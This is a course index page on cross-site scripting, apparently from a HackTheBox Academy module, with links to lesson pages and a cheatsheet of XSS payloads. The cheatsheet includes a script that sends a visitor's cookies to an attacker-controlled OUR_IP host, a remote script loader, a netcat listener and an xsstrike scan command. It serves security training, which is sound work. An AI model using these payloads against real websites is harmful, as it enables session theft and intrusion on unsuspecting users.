---
icon: code
noIndex: true
---


# Cross-Site Scripting (XSS)

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-cube" style="color:$primary;">:cube:</i></h3></td><td><h4>XSS Basics</h4></td><td></td><td><a href="xss-basics.md">xss-basics.md</a></td></tr><tr><td><h3><i class="fa-cube" style="color:$primary;">:cube:</i></h3></td><td><h4>XSS Attacks</h4></td><td></td><td><a href="xss-attacks.md">xss-attacks.md</a></td></tr><tr><td><h3><i class="fa-cube" style="color:$primary;">:cube:</i></h3></td><td><h4>Prévention XSS</h4></td><td></td><td><a href="xss-prevention.md">xss-prevention.md</a></td></tr><tr><td><h3><i class="fa-cube" style="color:$primary;">:cube:</i></h3></td><td><h4>Skills Assessment</h4></td><td></td><td><a href="skills-assessment.md">skills-assessment.md</a></td></tr></tbody></table>

<figure><img src="../../../../../.gitbook/assets/image (42).png" alt="" width="563"><figcaption></figcaption></figure>

<table data-card-size="large" data-view="cards"><thead><tr><th data-type="content-ref"></th><th data-hidden></th><th data-hidden data-type="checkbox"></th></tr></thead><tbody><tr><td><a href="xss-basics.md">xss-basics.md</a></td><td></td><td>false</td></tr><tr><td><a href="xss-attacks.md">xss-attacks.md</a></td><td></td><td>false</td></tr><tr><td><a href="xss-prevention.md">xss-prevention.md</a></td><td></td><td>false</td></tr><tr><td><a href="skills-assessment.md">skills-assessment.md</a></td><td></td><td>false</td></tr></tbody></table>

<details>

<summary>Cheatsheet</summary>

### Commands

| Code                                                                                          | Description                       |
| --------------------------------------------------------------------------------------------- | --------------------------------- |
| **XSS Payloads**                                                                              |                                   |
| `<script>alert(window.origin)</script>`                                                       | Basic XSS Payload                 |
| `<plaintext>`                                                                                 | Basic XSS Payload                 |
| `<script>print()</script>`                                                                    | Basic XSS Payload                 |
| `<img src="" onerror=alert(window.origin)>`                                                   | HTML-based XSS Payload            |
| `<script>document.body.style.background = "#141d2b"</script>`                                 | Change Background Color           |
| `<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>` | Change Background Image           |
| `<script>document.title = 'HackTheBox Academy'</script>`                                      | Change Website Title              |
| `<script>document.getElementsByTagName('body')[0].innerHTML = 'text'</script>`                | Overwrite website's main body     |
| `<script>document.getElementById('urlform').remove();</script>`                               | Remove certain HTML element       |
| `<script src="http://OUR_IP/script.js"></script>`                                             | Load remote script                |
| `<script>new Image().src='http://OUR_IP/index.php?c='+document.cookie</script>`               | Send Cookie details to us         |
| **Commands**                                                                                  |                                   |
| `python xsstrike.py -u "http://SERVER_IP:PORT/index.php?task=test"`                           | Run `xsstrike` on a url parameter |
| `sudo nc -lvnp 80`                                                                            | Start `netcat` listener           |
| `sudo php -S 0.0.0.0:80`                                                                      | Start `PHP` server                |

</details>
